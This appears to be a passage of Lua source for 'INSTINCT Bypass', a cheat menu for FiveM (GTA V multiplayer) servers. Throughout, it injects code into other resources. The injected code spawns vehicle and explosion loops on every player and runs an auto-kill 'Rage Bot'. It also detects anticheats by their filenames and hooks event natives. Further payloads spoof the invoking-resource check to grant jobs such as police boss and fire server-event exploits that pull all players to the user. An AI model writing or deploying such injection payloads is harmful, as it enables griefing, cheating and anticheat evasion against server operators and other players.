                            values = {
                                "Kosatka", "Tug", "Cargoplane", "Cargoplane 2", "Tanker Car", "Trailers 4", "Stunt", "Jugular", "Bus"
                            },
                            onSelect = function(value, checked)
                                if checked then
                                    local vehicleMap = {
                                        ["Kosatka"] = "kosatka",
                                        ["Tug"] = "tug",
                                        ["Cargoplane"] = "cargoplane",
                                        ["Cargoplane 2"] = "cargoplane2",
                                        ["Tanker Car"] = "tankercar",
                                        ["Trailers 4"] = "trailers4",
                                        ["Stunt"] = "stunt",
                                        ["Jugular"] = "jugular",
                                        ["Bus"] = "bus"
                                    }
                                    local vehicleHash = vehicleMap[value]

                                    MachoInjectResourceRaw(targetRes, string.format([[
                                        _G.SpamMassVehicleActive = true
                                        Citizen.CreateThread(function()
                                            while _G.SpamMassVehicleActive do
                                                local vehicleModel = "%s"

                                                RequestModel(vehicleModel)

                                                while not HasModelLoaded(vehicleModel) do
                                                    Wait(100)
                                                end

                                                local playerList = GetActivePlayers()
                                                for _, playerId in ipairs(playerList) do
                                                    local ped = GetPlayerPed(playerId)
                                                    local pos = GetEntityCoords(ped)
                                                    local heading = GetEntityHeading(ped)

                                                    local vehicle = CreateVehicle(vehicleModel, pos.x, pos.y, pos.z, heading, true, false)
                                                    SetEntityAsNoLongerNeeded(vehicle)
                                                end

                                                Citizen.Wait(350) 
                                            end
                                        end)
                                    ]], vehicleHash))
                                else
                                    self:Notify("info", "INSTINCT", "Vehicle Loop Stopped", 3000)
                                    MachoInjectResourceRaw(targetRes, [[
                                        _G.SpamMassVehicleActive = false
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Mass Explosion",
                            desc = "This will mass explosion to all players loop",
                            checked = false,
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResourceRaw(targetRes, [[
                                        _G.MassExplosionActive = true
                                        Citizen.CreateThread(function()
                                            while _G.MassExplosionActive do
                                                local modelName = "vestra"
                                                local playerList = GetActivePlayers()
                                                for _, playerId in ipairs(playerList) do
                                                    local targetPed = GetPlayerPed(playerId)
                                                    local modelHash = GetHashKey(modelName)
                                                    RequestModel(modelHash)
                                                    local startWait = GetGameTimer()
                                                    while not HasModelLoaded(modelHash) do
                                                        Citizen.Wait(10)
                                                        if GetGameTimer() - startWait > 5000 then
                                                            return
                                                        end
                                                    end
                                                    local headCoords = GetPedBoneCoords(targetPed, 31086, 0.0, 0.0, 0.3)
                                                    local spawnCoords = vector3(headCoords.x, headCoords.y, headCoords.z + 10.0)
                                                    local heading = GetEntityHeading(targetPed)
                                                    local veh = CreateVehicle(modelHash, spawnCoords.x, spawnCoords.y, spawnCoords.z, heading, true, false)
                                                    if veh == 0 then
                                                        SetModelAsNoLongerNeeded(modelHash)
                                                        return
                                                    end
                                                    SetEntityVisible(veh, false, 0)
                                                    SetEntityInvincible(veh, false)
                                                    SetVehicleDoorsLocked(veh, 1)
                                                    SetEntityAsMissionEntity(veh, true, true)
                                                    SetEntityVelocity(veh, 0.0, 0.0, -10.0)
                                                    Citizen.CreateThread(function()
                                                        while true do
                                                            Citizen.Wait(100)
                                                            if IsEntityOnGround(veh) then
                                                                AddExplosion(GetEntityCoords(veh).x, GetEntityCoords(veh).y, GetEntityCoords(veh).z, 2, 10.0, true, false, 1.0)
                                                                DeleteEntity(veh)
                                                                break
                                                            end
                                                        end
                                                    end)
                                                    SetModelAsNoLongerNeeded(modelHash)
                                                end
                                            end
                                        end)
                                    ]])
                                else
                                    self:Notify("info", "INSTINCT", "Mass Explosion Stopped", 3000)
                                    MachoInjectResourceRaw(targetRes, [[
                                        _G.MassExplosionActive = false
                                    ]])
                                end
                            end
                        },
                    }
                },
            }
        },
        {
            icon = 'ph-gear-six',
            label = "Settings Options",
            type = "subMenu",
            categories = {
                {
                    label = "Interface",
                    tabs = {
                        { icon = "", type = "button", label = "Menu Keybinds",
                            onSelect = function()
                                KeyboardInput("Choose Menu Key", "", function(val)
                                    for vk, name in pairs(MappedKeys) do
                                        if name:lower() == val:lower() then
                                            MenuKey = name
                                            Wait(250)
                                            INSTINCT:ShowUI()
                                            return
                                        end
                                    end
                                end, "keybind")
                            end
                        },
                        { icon = "", type = "scrollable", label = "Menu Positioning (X)", desc = "This is the menu positioning based on the X-Axis.", value = 1, values = { "Left", "Center", "Right" },
                            onSelect = function(val)
                                self:SendMessage({ action = "setMenuPosition", x = val })
                            end
                        },
                        { icon = "", type = "scrollable", label = "Menu Positioning (Y)", desc = "This is the menu positioning based on the Y-Axis.", value = 1, values = { "Top", "Middle", "Bottom" },
                            onSelect = function(val)
                                self:SendMessage({ action = "setMenuPosition", y = val })
                            end
                        },
                        { icon = "", type = "scrollable", value = 1, values = { "Default", "Black", "Red", "Pink", "Toto Oscar"}, label = "Menu Theme",
                            onSelect = function(value)
                                if value == "Default" then
                                    INSTINCT:SendMessage({ action = "updateBanner", bannerColor = "127, 8, 133", bannerLink = "https://i.pinimg.com/1200x/22/03/41/220341fea0aac96441f62be7786dda0c.jpg" })
                                elseif value == "Black" then
                                    INSTINCT:SendMessage({ action = "updateBanner", bannerColor = "0, 0, 0", bannerLink = "https://file.garden/aw8mI15REPzrIqni/1.png" })
                                elseif value == "Red" then
                                    INSTINCT:SendMessage({ action = "updateBanner", bannerColor = "110, 7, 7", bannerLink = "https://file.garden/aw8mI15REPzrIqni/xx.png" })
                                elseif value == "Pink" then
                                    INSTINCT:SendMessage({ action = "updateBanner", bannerColor = "242, 82, 218", bannerLink = "https://file.garden/aw8mI15REPzrIqni/prodigy.png" })
                                elseif value == "Toto Oscar" then
                                    INSTINCT:SendMessage({ action = "updateBanner", bannerColor = "89, 2, 2", bannerLink = "https://file.garden/aw8mI15REPzrIqni/mainins.png" })
                                end
                            end
                        },
                        { type = "divider", label = "Utils" },
                        { type = "checkbox", label = "Show Keybind List", checked = false, desc = "This will show your keybinds.",
                            onSelect = function(checked)
                                if checked then
                                    INSTINCT:ShowKeybindList()
                                else
                                    INSTINCT:HideKeybindList()
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Show Spectator List",
                            checked = false,
                            onSelect = function(checked)
                                isSpectatorListVisible = checked
                                if not checked then
                                    INSTINCT:SendMessage({ action = "displaySpectators", visible = false })
                                end
                            end
                        },
                    }
                },
                {
                    label = "Anticheat",
                    tabs = {
                        {
                            type = "button",
                            label = "Anticheat Checker",
                            desc = 'this will check for you common anticheats on the server',
                            icon = "",
                            onSelect = function()
                                local numResources = GetNumResources()
                                local acDetected = false
                                local detectedACs = {}

                                local function checkForACFiles(resourceName)
                                    local acFiles = {
                                        {file = "shared_fg-obfuscated.lua", name = "FiveGuard"},
                                        {file = "resource/waveshield.js", name = "WaveShield"},
                                        {file = "src/fire-client.lua", name = "FireAC"},
                                        {file = "src/include/client.lua", name = "ElectronAC"},
                                        {file = "client/client-obfuscated.lua", name = "CyberAnticheat"},
                                        {file = "ai_sh-life_shield-module.lua", name = "LifeShield"},
                                        {file = "classes/class.lua", name = "ReaperV4"},
                                        {file = "html/libs/three.eas.js", name = "Eagle AC"},
                                        {file = "secureserve.key", name = "SecureServe"},
                                        {file = "modules/secure/shared.lua", name = "Sentinel AC"}
                                    }

                                    for _, ac in ipairs(acFiles) do
                                        local file = LoadResourceFile(resourceName, ac.file)
                                        if file then
                                            print("Found " .. ac.name .. " in resource: " .. resourceName .. " with file: " .. ac.file)
                                            return {name = ac.name, resourceName = resourceName}
                                        else
                                        end
                                    end
                                    return nil
                                end

                                for i = 0, numResources - 1 do
                                    local resourceName = GetResourceByFindIndex(i)
                                    local acDetails = checkForACFiles(resourceName)
                                    if acDetails then
                                        table.insert(detectedACs, acDetails)
                                        acDetected = true
                                    end
                                end

                                if acDetected then
                                    local acMessage = "AC Detected:\n"
                                    for _, ac in ipairs(detectedACs) do
                                        acMessage = acMessage .. ac.name .. " in " .. ac.resourceName .. "\n"
                                    end
                                    self:Notify("info", "INSTINCT", acMessage, 3000)
                                else
                                    self:Notify("info", "INSTINCT", "No Anti-Cheat Found !", 3000)
                                end
                            end
                        },
                    }
                },
                {
                    label = "Rage Bot",
                    tabs = {
                        {
                            type = "checkbox",
                            label = "Enable",
                            checked = fovEnabled,
                            onSelect = function(checked)
                                fovEnabled = checked
                                INSTINCT:SendMessage({
                                    action = "updateFOV",
                                    enabled = fovEnabled,
                                    show = fovShow,
                                    radius = fovRadius
                                })
                                if checked then
                                    self:Notify("info", "INSTINCT", "RageBot Started", 3000)

                                    MachoInjectResourceRaw("any", string.format([[
                                        _G.KillEveryoneLoop = true
                                        local weaponName = 'vehicle_weapon_subcar_mg'
                                        _G.fovLimit = %s 

                                        CreateThread(function()
                                            local weapon = GetHashKey(weaponName)
                                            
                                            RequestWeaponAsset(weapon, 31, 26)
                                            while not HasWeaponAssetLoaded(weapon) and _G.KillEveryoneLoop do 
                                                Wait(500) 
                                            end

                                            while _G.KillEveryoneLoop do
                                                local selfPed = PlayerPedId()
                                                local selfCoords = GetEntityCoords(selfPed)

                                                local players = GetActivePlayers()
                                                for _, playerId in ipairs(players) do
                                                    local targetPed = GetPlayerPed(playerId)

                                                    if targetPed ~= selfPed and DoesEntityExist(targetPed) and not IsPedDeadOrDying(targetPed, true) then
                                                        local targetCoords = GetEntityCoords(targetPed)
                                                        local onScreen, screenX, screenY = GetScreenCoordFromWorldCoord(targetCoords.x, targetCoords.y, targetCoords.z)
                                                        
                                                        if onScreen then
                                                            local dx = screenX - 0.5
                                                            local dy = screenY - 0.5
                                                            local distToCenter = math.sqrt(dx*dx + dy*dy) * 1000 

                                                            if distToCenter <= _G.fovLimit then
                                                                ShootSingleBulletBetweenCoords(
                                                                    targetCoords.x, targetCoords.y, targetCoords.z + 0.5, 
                                                                    targetCoords.x, targetCoords.y, targetCoords.z, 
                                                                    100, true, weapon, selfPed, true, false, 1000.0
                                                                )
                                                            end
                                                        end
                                                    end
                                                end
                                                Wait(10)
                                            end
                                        end)
                                    ]], fovRadius))
                                else
                                    MachoInjectResourceRaw("any", [[ _G.KillEveryoneLoop = false ]])
                                    self:Notify("info", "INSTINCT", "RageBot Stopped", 3000)
                                end
                            end
                        },
                        { type = "divider", label = "Settings" },
                        {
                            type = "slider-checkbox",
                            label = "Show FOV Circle",
                            scrollType = "onScroll",
                            checked = fovShow,
                            value = fovRadius,
                            step = 1, min = 1, max = 200,
                            onSelect = function(sliderValue, checked)
                                fovShow = checked
                                MachoInjectResourceRaw("any", string.format([[ _G.fovLimit = %s ]], sliderValue))

                                INSTINCT:SendMessage({
                                    action = "updateFOV",
                                    enabled = fovEnabled,
                                    show = fovShow,
                                    radius = sliderValue
                                })
                            end
                        },
                    }
                }
            }
        },
    }

    CurrentMenu = ActiveMenu
    CurrentCategories = nil
    CurrentCategoryIndex = 1
    HoveredIndex = 1
end

local function AddTrigger(data)
    for _, menu in ipairs(ActiveMenu) do
        if menu.label == "Server Options" then
            for _, cat in ipairs(menu.categories) do
                if cat.label == "Triggers" then
                    cat.tabs[#cat.tabs + 1] = data
                    return
                end
            end
        end
    end
end

function INSTINCT:UpdateTabChecked(menu, label, checked)
    for _, tab in pairs(menu or {}) do
        if tab.label == label and (tab.type == "checkbox" or tab.type == "slider-checkbox" or tab.type:find("checkbox")) then
            tab.checked = checked
        elseif tab.type == "subMenu" then
            if tab.categories then
                for _, cat in pairs(tab.categories) do
                    self:UpdateTabChecked(cat.tabs, label, checked)
                end
            end

            if tab.subTabs then
                self:UpdateTabChecked(tab.subTabs, label, checked)
            end
        end
    end
end

function INSTINCT:ShowKeybindList(binds)
    self:SendMessage({ action = "displayBinds", visible = true, binds = binds })
end

function INSTINCT:HideKeybindList()
    self:SendMessage({ action = "displayBinds", visible = false })
end

function INSTINCT:GetNearbyPlayers(coords, maxDistance, includePlayer)
    local nearby = {}
    -- local myPed = PlayerPedId()
    maxDistance = maxDistance or 500.0

    -- if not myPed or not DoesEntityExist(myPed) or not IsPlayerPlaying(PlayerId()) then
    --     nearby = {}
    --     return nearby
    -- end

    local activePlayers = GetActivePlayers()

    if activePlayers then
        for _, playerId in ipairs(activePlayers) do
            if includePlayer or playerId ~= PlayerId() then
                local ped = GetPlayerPed(playerId)
                if ped and DoesEntityExist(ped) and IsEntityAPed(ped) and not IsEntityDead(ped) then
                    local playerCoords = GetEntityCoords(ped)
                    if playerCoords then
                        local distance = #(coords - playerCoords)
                        if distance <= maxDistance then
                            nearby[#nearby + 1] = {
                                name = GetPlayerName(playerId),
                                serverId = GetPlayerServerId(playerId)
                            }
                        end
                    end
                end
            end
        end
    else
        local handle, ped = FindFirstPed()
        local success

        repeat
            if ped and IsPedAPlayer(ped) and DoesEntityExist(ped) then
                local playerId = NetworkGetPlayerIndexFromPed(ped)
                if playerId ~= -1 and (includePlayer or playerId ~= PlayerId()) then
                    local playerCoords = GetEntityCoords(ped)
                    if playerCoords then
                        local distance = #(coords - playerCoords)
                        if distance <= maxDistance then
                            nearby[#nearby + 1] = {
                                name = GetPlayerName(playerId),
                                serverId = GetPlayerServerId(playerId)
                            }
                        end
                    end
                end
            end
            success, ped = FindNextPed(handle)
        until not success
        EndFindPed(handle)
    end

    if #nearby == 0 then
        nearby = {}
    end

    return nearby
end

CreateThread(function()
    INSTINCT:Initialize()
    INSTINCT:BuildDefaultMenu()
    INSTINCT:UpdateElements(CurrentMenu)
    Wait(1000)
    INSTINCT:Notify("success", "INSTINCT", "Successfully loaded INSTINCT Bypass!", 3000)
    Wait(1000)
    INSTINCT:Notify("info", "INSTINCT", "Your key will never expire, thanks for using INSTINCT Bypass!", 3000)
    Wait(1000)

    if GetResourceState("ox_lib") == "started" or GetResourceState("lb-phone") == "started" or GetResourceState("monitor") == "started" or GetResourceState("core") == "started" or GetResourceState("es_extended") == "started" or GetResourceState("qb-core") == "started" or GetResourceState("ox_lib") == "started" then
        AddTrigger({
            type = "button",
            label = "Deobfuscate Events",
            onSelect = function()
                INSTINCT:HideUI()
                local resourceName = nil
                local done = false

                KeyboardInput("Resource Name", "", function(val)
                    if val and val ~= "" then
                        resourceName = val
                    end
                    done = true
                end, "typeable")

                while not done do
                    Wait(100)
                end

                if not resourceName or resourceName == "" then
                    MachoMenuNotification("Error", "No resource name entered.")
                    INSTINCT:ShowUI()
                    return
                end

                if GetResourceState(resourceName) ~= "started" then
                    MachoMenuNotification("Error", "Resource ^3" .. resourceName .. "^7 is not started or doesn’t exist.")
                    INSTINCT:ShowUI()
                    return
                end

                local payload = [[
                    local d = function(t)
                        local s = ""
                        for i = 1, #t do s = s .. string.char(t[i]) end
                        return s
                    end
                    local g = function(e) return _G[d(e)] end
                    local w = function(ms) Citizen.Wait(ms) end

                    local function SimpleJsonEncode(value)
                        if type(value) == "table" then
                            local parts = {}
                            local isArray = true
                            local maxIndex = 0
                            for k, _ in pairs(value) do
                                if type(k) ~= "number" or k < 1 or math.floor(k) ~= k then
                                    isArray = false
                                    break
                                end
                                maxIndex = math.max(maxIndex, k)
                            end
                            if isArray then
                                for i = 1, maxIndex do
                                    local v = value[i]
                                    parts[i] = v == nil and "null" or SimpleJsonEncode(v)
                                end
                                return "[" .. table.concat(parts, ",") .. "]"
                            else
                                for k, v in pairs(value) do
                                    if type(k) == "string" then
                                        parts[#parts + 1] = "\"" .. k .. "\":" .. SimpleJsonEncode(v)
                                    end
                                end
                                return "{" .. table.concat(parts, ",") .. "}"
                            end
                        elseif type(value) == "string" then
                            return "\"" .. tostring(value):gsub("\"", "\\\"") .. "\""
                        elseif type(value) == "number" or type(value) == "boolean" then
                            return tostring(value)
                        elseif value == nil then
                            return "null"
                        else
                            return "\"[unserializable:" .. type(value) .. "]\""
                        end
                    end

                    local function HookNative(nativeName, newFunction)
                        local original = _G[nativeName]
                        if original and type(original) == "function" then
                            _G[nativeName] = function(...)
                                local info = debug.getinfo(2, "Sln")
                                return newFunction(original, ...)
                            end
                        end
                    end

                    local te = d({84,114,105,103,103,101,114,69,118,101,110,116})  -- TriggerEvent
                    local tse = d({84,114,105,103,103,101,114,83,101,114,118,101,114,69,118,101,110,116}) -- TriggerServerEvent

                    HookNative(te, function(orig, eventName, ...)
                        local args = {...}
                        local encoded = {}
                        for i, arg in ipairs(args) do
                            encoded[i] = SimpleJsonEncode(arg)
                        end
                        print("^7[^5CLIENT^7] [^3EVENT^7]:", eventName, table.concat(encoded, ", "))
                        return orig(eventName, ...)
                    end)

                    HookNative(tse, function(orig, eventName, ...)
                        local args = {...}
                        local encoded = {}
                        for i, arg in ipairs(args) do
                            encoded[i] = SimpleJsonEncode(arg)
                        end
                        print("^7[^5SERVER^7] [^3EVENT^7]:", eventName, table.concat(encoded, ", "))
                        return orig(eventName, ...)
                    end)
                ]]

                Injection(resourceName, payload)

                MachoMenuNotification("Injector", "Hooks injected into ^3" .. resourceName .. "^7 successfully!")
                INSTINCT:ShowUI()
            end
        })
    end

    if GetResourceState("WC_EMOTES_V5") == "started" then
        AddTrigger({
            type = "button",
            label = "Bring All Nearby Players",
            onSelect = function()
                INSTINCT:Notify("success", "INSTINCT", "Attempting to bring all players", 3000)
                MachoInjectResourceRaw("WC_EMOTES_V5", [[
                    local function TriggerTaraEmote()
                        TriggerServerEvent('ServerValidEmote', '-1', 'köpek', 'köpek', 1405553601)
                    end

                    TriggerTaraEmote()
                ]])
            end
        })
    end

    if GetResourceState("dpemotes") == "started" then
        AddTrigger({
            type = "button",
            label = "Bring All Nearby Players",
            onSelect = function()
                INSTINCT:Notify("success", "INSTINCT", "Attempting to bring all players", 3000)
                MachoInjectResourceRaw("dpemotes", [[
                    local function TriggerTaraEmote()
                        TriggerServerEvent('ServerValidEmote', '-1', 'köpek', 'köpek', 1405553601)
                    end

                    TriggerTaraEmote()
                ]])
            end
        })
    end

    if GetResourceState("rpemotes") == "started" then
        AddTrigger({
            type = "button",
            label = "Bring All Nearby Players",
            onSelect = function()
                if IsDetections then
                    INSTINCT:Notify("info", "INSTINCT", "Security detected Method disabled.", 3000)
                else
                    INSTINCT:Notify("success", "INSTINCT", "Attempting to bring all players", 3000)
                    MachoInjectResourceRaw("rpemotes", [[
                        local function SafeWrap(fn)
                            return function(...)
                                if type(fn) == 'function' then
                                    return fn(...)
                                end
                            end
                        end

                        local SafeSTrigger = SafeWrap(TriggerServerEvent)
                        SafeSTrigger('rpemotes:server:confirmEmote', '-1', 'cuffedfront', 'cuffedfront', 1405553601)
                    ]])
                end
            end
        })
    elseif GetResourceState("rpemotes-reborn") == "started" then
        AddTrigger({
            type = "button",
            label = "Bring All Nearby Players",
            onSelect = function()
                if IsDetections then
                    INSTINCT:Notify("info", "INSTINCT", "Security detected Method disabled.", 3000)
                else
                    INSTINCT:Notify("success", "INSTINCT", "Attempting to bring all players", 3000)
                    MachoInjectResourceRaw("rpemotes", [[
                        local function SafeWrap(fn)
                            return function(...)
                                if type(fn) == 'function' then
                                    return fn(...)
                                end
                            end
                        end

                        local SafeSTrigger = SafeWrap(TriggerServerEvent)
                        SafeSTrigger('rpemotes:server:confirmEmote', '-1', 'cuffedfront', 'cuffedfront', 1405553601)
                    ]])
                end
            end
        })
    end

    if GetResourceState("pma-voice") == "started" then
        AddTrigger({
            type = "button",
            label = "Connect Radio Frequency",
            onSelect = function()
                KeyboardInput("Enter Radio Frequency", "", function(val)
                    if val and val ~= "" then
                        local radioChannel = tonumber(val) or 0

                        if radioChannel > 0 then
                            MachoInjectResource("pma-voice", string.format([[
                                local channel = tonumber("%s")
                                if channel then
                                    exports["pma-voice"]:setRadioChannel(channel)
                                    exports["pma-voice"]:setVoiceProperty("radioEnabled", true)
                                end
                            ]], radioChannel))
                            INSTINCT:Notify("info", "INSTINCT", "Successfully connected to " .. radioChannel, 2000)
                        else
                            INSTINCT:Notify("error", "INSTINCT", "Invalid radio frequency entered.", 4000)
                        end
                    else
                        INSTINCT:Notify("info", "INSTINCT", "Radio frequency connection cancelled.", 2000)
                    end
                end, "typeable")
            end
        })
    end

    if GetResourceState("pma-voice") == "started" then
        AddTrigger({
            type = "button",
            label = "Leave Radio Frequency",
            onSelect = function()
                INSTINCT:Notify("info", "INSTINCT", "Leave radio successfully", 2000)
                MachoInjectResource("pma-voice", [[
                    exports["pma-voice"]:setRadioChannel(0)
                    exports["pma-voice"]:setVoiceProperty("radioEnabled", false)
                ]])
            end
        })
    end

    if GetResourceState("es_extended") == "started" then
        AddTrigger({
            type = "button",
            label = "Setjob",
            onSelect = function()
                INSTINCT:HideUI()

                local function GetInput(title, default)
                    local result = nil
                    local done = false
                    KeyboardInput(title, default or "", function(val)
                        result = val
                        done = true
                    end, "typeable")
                    while not done do Wait(0) end
                    return result
                end

                local jobName = GetInput("Job Name (Ex: police, ambulance, mechanic)", "")
                if not jobName or jobName == "" then
                    INSTINCT:Notify("error", "INSTINCT", "Invalid Job", 3000)
                    INSTINCT:ShowUI()
                    return
                end

                local inputGrade = GetInput("Grade (Ex: 0-10)", "")
                local jobGrade = tonumber(inputGrade) or 0

                MachoInjectResource("es_extended", string.format([[
                    local function hNative(nativeName, newFunction)
                        local originalNative = _G[nativeName]
                        if not originalNative then return end
                        _G[nativeName] = function(...)
                            return newFunction(originalNative, ...)
                        end
                    end

                    local fake_execution_data = {
                        ran_from_cheat = false,
                        path = "core/server/main.lua",
                        execution_id = "324341234567890"
                    }

                    local original_GIRD = GetInvokingResourceData
                    _G.GetInvokingResourceData = function()
                        return fake_execution_data
                    end

                    ESX.SetPlayerData("job", {
                        name = "%s",
                        label = "%s",
                        grade = %d,
                        grade_name = "boss",
                        grade_label = "Boss"
                    })

                    TriggerEvent('esx:setJob', {
                        name = "%s",
                        label = "%s",
                        grade = %d,
                        grade_name = "boss",
                        grade_label = "Boss"
                    })

                    _G.GetInvokingResourceData = original_GIRD
                ]], jobName, jobName:upper(), jobGrade, jobName, jobName:upper(), jobGrade))

                INSTINCT:Notify("success", "INSTINCT", "Job Set: " .. jobName, 4000)
                INSTINCT:ShowUI()
            end
        })
    end

    if GetResourceState("wasabi_multijob") == 'started' then
        AddTrigger({ type = "button", label = "Set Job #3 (Police)",
            onSelect = function()
            MachoInjectResource2(NewThreadNs, "wasabi_multijob", [[
                local job = { label = "Police", name = "police", grade = 1, grade_label = "Officer", grade_name = "officer" }
                CheckJob(job, true) 
            ]])
            MachoInjectResource2(NewThreadNs, "wasabi_multijob", [[
                SelectJobMenu({ job = 'police', grade = 1, label = 'Police', boss = true, onDuty = false })
            ]])
            end
        })
    end

    if GetResourceState("wasabi_multijob") == 'started' then
        AddTrigger({ type = "button", label = "Set Job #2 (EMS)",
            onSelect = function()
            MachoInjectResource2(NewThreadNs, "wasabi_multijob", [[
                local job = { label = "EMS", name = "ambulance", grade = 1, grade_label = "Medic", grade_name = "medic", boss = false, onDuty = true }
                CheckJob(job, true)
            ]])
            MachoInjectResource2(NewThreadNs, "wasabi_multijob", [[
                SelectJobMenu({ job = 'ambulance', grade = 5, label = 'Ambulance', boss = true, onDuty = false })
            ]])
            end
        })
    end

    if GetResourceState("wasabi_crutch") == "started" then
        AddTrigger({
            type = "button",
            label = "Remove Crutch",
            onSelect = function()
                MachoInjectResource2(NewThreadNs, "wasabi_crutch", [[
                    _G.setWeaponsEnabled = function()
                        LocalPlayer.state.canUseWeapons = true
                    end

                    _G.StopCrutchLoop = true
                    _G.BreakLoop = true

                    if DisableKeys then
                        DisableKeys.crutch = nil
                    end

                    _G.setWeaponsEnabled()

                    ResetPedMovementClipset(PlayerPedId())

                    local pool = GetGamePool("CObject")

                    for _, obj in pairs(pool) do
                        if DoesEntityExist(obj) then
                            if GetEntityModel(obj) == GetHashKey("crutch") then
                                DeleteObject(obj)
                            end
                        end
                    end

                    _G.isCrutchActive = false
                    _G.crutchTimer = 0
                    _G.StartCrutchLoop = function() end
                ]])
            end
        })
    end

    if GetResourceState("wasabi_crutch") == "started" then
        AddTrigger({
            type = "button",
            label = "Remove Wheelchair",
            onSelect = function()
                MachoInjectResource2(NewThreadNs, "wasabi_crutch", [[
                    _G.setWeaponsEnabled = function()
                        LocalPlayer.state.canUseWeapons = true
                    end

                    _G.StopChairLoop = true
                    _G.BreakLoop = true

                    if DisableKeys then
                        DisableKeys.chair = nil
                    end

                    _G.setWeaponsEnabled()

                    local ped = PlayerPedId()

                    if IsPedInAnyVehicle(ped, false) then
                        local veh = GetVehiclePedIsIn(ped, false)
                        DeleteVehicle(veh)
                    end

                    _G.isWheelchairActive = false
                    _G.crutchTimer = 0
                    _G.StartChairLoop = function() end
                ]])
            end
        })
    end

    if GetResourceState("rryban_secure") == "started" then
        AddTrigger({
            type = "subMenu",
            label = "Ryban Exploit",
            categories = {
                {
                    label = "Exploit",
                    tabs = {
                        {
                            label = "Clothing",
                            type = "button",
                            onSelect = function()
                                MachoInjectResource2(NewThreadNs, "illenium-appearance", [[
                                    local currentAppearance = client.getAppearance()

                                    local fullConfig = GetDefaultConfig()
                                    fullConfig.ped = true
                                    fullConfig.headBlend = true
                                    fullConfig.faceFeatures = true
                                    fullConfig.headOverlays = true
                                    fullConfig.components = true
                                    fullConfig.props = true
                                    fullConfig.tattoos = false

                                    fullConfig.enableExit = true
                                    fullConfig.disableSave = false

                                    local customSubmitCallback = function(appearance)
                                        if appearance then
                                            client.setPlayerAppearance(appearance)
                                        end
                                    end

                                    client.startPlayerCustomization(customSubmitCallback, fullConfig)
                                ]])
                            end
                        },
                        {
                            label = "Heal & Hunger/Thirst",
                            type = "button",
                            onSelect = function()
                                MachoInjectResource2(NewThreadNs, "esx_ambulancejob", [[
                                    local data = {}
                                    data.heal = true
                                    healPlayer(data)
                                ]])
                            end
                        },
                        {
                            label = "Remove Bleeding",
                            type = "button",
                            desc = "This will remove your all bleeding.",
                            onSelect = function()
                                MachoInjectResource2(NewThreadNs, "esx_ambulancejob", [[
                                    exports.esx_ambulancejob:StopBleeding()
                                ]])
                            end
                        },
                        {
                            label = "Remove Stress",
                            type = "button",
                            onSelect = function()
                                MachoInjectResource2(NewThreadNs, "ox_inventory", [[
                                    LocalPlayer.state:set('stress', -50)
                                ]])
                            end
                        },
                    }
                },
            }
        })
    end

    if GetResourceState("cfx-praryo-kernel") == "started" then
        AddTrigger({
            type = "subMenu",
            label = "NXGN Exploit",
            categories = {
                {
                    label = "Exploit",
                    tabs = {
                        {
                            label = "Macho Pills",
                            type = "button",
                            desc = "Fully restores vitals, removes stress, and boosts speed.",
                            onSelect = function()
                                executeCode("ox_inventory", [[
                                    local illegalProduct1 = 0
                                    SafeRunNative(Wait, 2500)
                                    SafeRunNative(SetEntityHealth, PlayerPedId(), 200)
                                    SafeRunNative(SetPedArmour, PlayerPedId(), 95)
                                    SafeRunNative(ResetPlayerStamina, PlayerPedId())
                                    exports["cfx-praryo-groups"]:ResetBleeding()
                                    
                                    SafeRunNative(CreateThread, function()
                                        illegalProduct1 = illegalProduct1 + 1500
                                        
                                        SafeRunNative(SetPedMoveRateOverride, PlayerPedId(), 10.0)
                                        SafeRunNative(SetRunSprintMultiplierForPlayer, PlayerPedId(), 1.2)
                                        
                                        while illegalProduct1 > 0 do
                                            SafeRunNative(Wait, 1000)
                                            illegalProduct1 = illegalProduct1 - 1000
                                        end
                                        
                                        SafeRunNative(SetPedMoveRateOverride, PlayerPedId(), 10.0)
                                        SafeRunNative(SetRunSprintMultiplierForPlayer, PlayerPedId(), 1.0)  
                                    end)
                                ]])
                            end
                        },
                        {
                            label = "Golden Pill",
                            type = "button",
                            desc = "Fully restores vitals, and removes bleeding.",
                            onSelect = function()
                                executeCode("ox_inventory", [[
                                    SafeRunNative(Wait, 2500)
                                    SafeRunNative(SetEntityHealth, PlayerPedId(), 200)
                                    SafeRunNative(SetPedArmour, PlayerPedId(), 95)
                                    exports["cfx-praryo-groups"]:ResetBleeding()
                                ]])
                            end
                        },
                        {
                            label = "Purple Haze",
                            type = "button",
                            desc = "Fully restores vitals, removes stress, and boosts speed.",
                            onSelect = function()
                                executeCode("ox_inventory", [[
                                    SafeRunNative(Wait, 2500)
                                    SafeRunNative(SetEntityHealth, PlayerPedId(), 200)
                                    SafeRunNative(SetPedArmour, PlayerPedId(), 95)
                                    exports["cfx-praryo-groups"]:ResetBleeding()
                                ]])
                            end
                        },
                        {
                            label = "Remove Bleeding",
                            type = "button",
                            desc = "This will remove your all bleeding.",
                            onSelect = function()
                                executeCode("any", [[
                                    exports["cfx-praryo-groups"]:ResetBleeding()
                                ]])
                            end
                        },
                    }
                },
            }
        })
    end

    KeyboardInput("Choose Menu Key", "", function(val)
        for vk, name in pairs(MappedKeys) do
            if name:lower() == val:lower() then
                MenuKey = name
                Wait(250)
                INSTINCT:ShowUI()
                return
            end
        end
    end, "keybind")

    local lastSliderPress = 0
    local sliderDelay = 120

    while true do
        Wait(0)

        if FreecamEnabled then
            local hoveredOption = FreecamOptions[FreecamHoveredIndex]

            -- Scroll Wheel
            if IsControlJustReleased(0, 14) then -- Wheel Down
                FreecamHoveredIndex = (FreecamHoveredIndex % #FreecamOptions) + 1
                MachoSendDuiMessage(DUI, json.encode({ action = "scroll", direction = "down" }))
            end

            if IsControlJustReleased(0, 15) then -- Wheel Up
                FreecamHoveredIndex = (FreecamHoveredIndex - 2) % #FreecamOptions + 1
                MachoSendDuiMessage(DUI, json.encode({ action = "scroll", direction = "up" }))
            end

            if hoveredOption == "Shoot Weapon" then
                if IsDisabledControlJustPressed(0, 44) then -- Q
                    CurrentWeaponIndex = (CurrentWeaponIndex - 2) % #FreecamWeaponList + 1
                    MachoSendDuiMessage(DUI, json.encode({ action = "updateWeapon", index = CurrentWeaponIndex }))
                end
                if IsDisabledControlJustPressed(0, 38) then -- E
                    CurrentWeaponIndex = (CurrentWeaponIndex % #FreecamWeaponList) + 1
                    MachoSendDuiMessage(DUI, json.encode({ action = "updateWeapon", index = CurrentWeaponIndex }))
                end
